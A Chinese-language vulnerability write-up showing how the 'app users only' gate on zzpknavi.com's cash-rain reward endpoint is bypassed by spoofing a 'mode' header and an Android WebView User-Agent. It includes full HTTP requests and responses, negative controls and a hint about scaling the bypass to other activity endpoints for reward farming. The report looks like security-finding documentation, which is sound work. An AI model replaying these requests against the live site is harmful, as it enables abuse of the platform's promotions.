# zzpknavi.com 红包雨领取「仅 APP 用户」门禁绕过

## 0. 结论
`POST /api/cashRainActivity/receiveCashRainReward` 的第一层门禁「仅 APP 用户可领取」不是服务端判定，
而是读请求侧可伪造的信号（请求头 `mode` ∈ {2,3,4} + 移动端 WebView UA）。
伪造后服务端把它当作 APP 用户，进入第二层「当日充值用户」校验。
本次未产生任何资金入账 → 越权/逻辑门禁绕过（medium），非资金级。

## 1. 前置条件
- HTTPS 可达 `https://zzpknavi.com`（Cloudflare 前置，普通客户端可直连）。
- 本机有 TUN/fake-IP/全局代理时：`curl --noproxy '*'`，python `requests(trust_env=False)` / `urllib` 直连，
  否则会拿到代理拦截页造成假阴性。
- 一个有效 `Access-Token`：
  - 自注册：`POST /api/user/phoneRegister`（无短信/图形验证）；
  - 或登录：`POST /api/user/phoneLogin`，body `{"phone":"<TEST_PHONE>","phone_prefix":"92","password":"<REDACTED>","ts":<unix>}`。
- 所有 `/api/*` 请求需带 `Front-Host: zzpknavi.com`；建议带 `Current-Language: english`。
- 该路由在前端 whiteList 中，不校验 `ts`/`sign`（否则需从公开前端 JS 提取 sign key）。

## 2. 复现步骤

### 步骤 1 · 取 token
```http
POST /api/user/phoneLogin HTTP/1.1
Host: zzpknavi.com
Content-Type: application/json
Front-Host: zzpknavi.com

{"phone":"<TEST_PHONE>","phone_prefix":"92","password":"<REDACTED>","ts":1762700000}
```
```json
HTTP 200 {"code":1,"data":{"accessToken":"<token>", ...},"msg":"Login successful"}
```
（本次使用账号 user_id=10046，未充值，activity_balance=1438.6）

### 步骤 2 · 基线（网页请求被拒）
```http
POST /api/cashRainActivity/receiveCashRainReward HTTP/1.1
Host: zzpknavi.com
Content-Type: application/json
Front-Host: zzpknavi.com
Current-Language: english
Access-Token: <token>
User-Agent: Mozilla/5.0

{}
```
```json
HTTP 200 (55B) {"code":0,"data":[],"msg":"Only app users can receive"}
```

### 步骤 3 · 绕过（自报 mode=4 + App UA）
```http
POST /api/cashRainActivity/receiveCashRainReward HTTP/1.1
Host: zzpknavi.com
Content-Type: application/json
Front-Host: zzpknavi.com
Current-Language: english
Access-Token: <token>
mode: 4
User-Agent: Mozilla/5.0 (Linux; Android 13; SM-G991B Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/119.0.6045.163 Mobile Safari/537.36

{}
```
```json
HTTP 200 (61B) {"code":0,"data":[],"msg":"Only recharged users can receive"}
```
→ 门禁被翻过：服务端已把它当成 APP 用户，进入「当日充值用户」校验
（该账号 recharge_amount_today=0.00，故第二层仍拒绝，属预期）。

### 步骤 4 · 阴性对照（证明差异由该头驱动）
| 变体 | 响应 |
|---|---|
| 不带 mode（桌面 UA） | 55B `Only app users can receive` |
| `mode: 0` | 55B 同上 |
| `mode: abc` | 55B 同上 |
| `mode: 2` + App UA | 61B `Only recharged users can receive` |
| `mode: 3` + App UA | 61B 同上 |
| `mode: 4` + App UA（重复投递） | 61B 同上（可稳定复现） |

### 步骤 5 · 资金真值对照（定级用）
领取前后各一次：
- `POST /api/user/getUserInfo` → `balance` 恒 0
- `POST /api/pddActivity/getActivityData` → `activity_balance` 恒 1438.6、`spin_chance_count` 恒 0

零变化 ⇒ 未造成资金入账。

## 3. 判据
1. 同账号、同 token、同 body，仅改请求头，响应文案/长度从 55B 变 61B；
2. 非 {2,3,4} 的取值不通过门禁（阴性对照成立）；
3. 可重复投递稳定复现；
4. 余额真值零变化（避免把它误报成资金级）。

## 4. 影响与定位
客户端可控的身份标记被服务端当作授权依据。H5/网页端用户可绕过「平台归属（仅 APP）」限制，
抵达真正的资金门槛（当日充值）之前的最后一层逻辑。
本身未入账，故定 medium；若同一 `mode` 头还参与其他活动接口（如领取次数、签到、抽奖），
该模式可放大为批量薅羊毛 —— 值得横向排查同族 `/api/*Activity/*` 接口。

## 5. 失败时常见原因
- 401 / 未登录：`Access-Token` 缺失或该路由需要 sign（确认 `Front-Host` 头与 whiteList）。
- 恒回 55B：mode 值不在服务端接受集合，或该版本改为读签名/设备指纹而非裸头。
- 恒回 61B 但无入账：第二层「当日充值」在正常工作（预期）。
- 回 HTML / 502：命中 CF 挑战页或源站不通，检查本地代理是否改写请求。

## 6. 未闭环点
本轮未隔离「`mode` 头」与「App UA」各自贡献，也未用已充值账号验证能否真正领取。
后续复现建议补一发 UA-only 对照（缺省 mode + App UA），并做 `mode` 与 `device`/`platform` 等同类头的组合矩阵。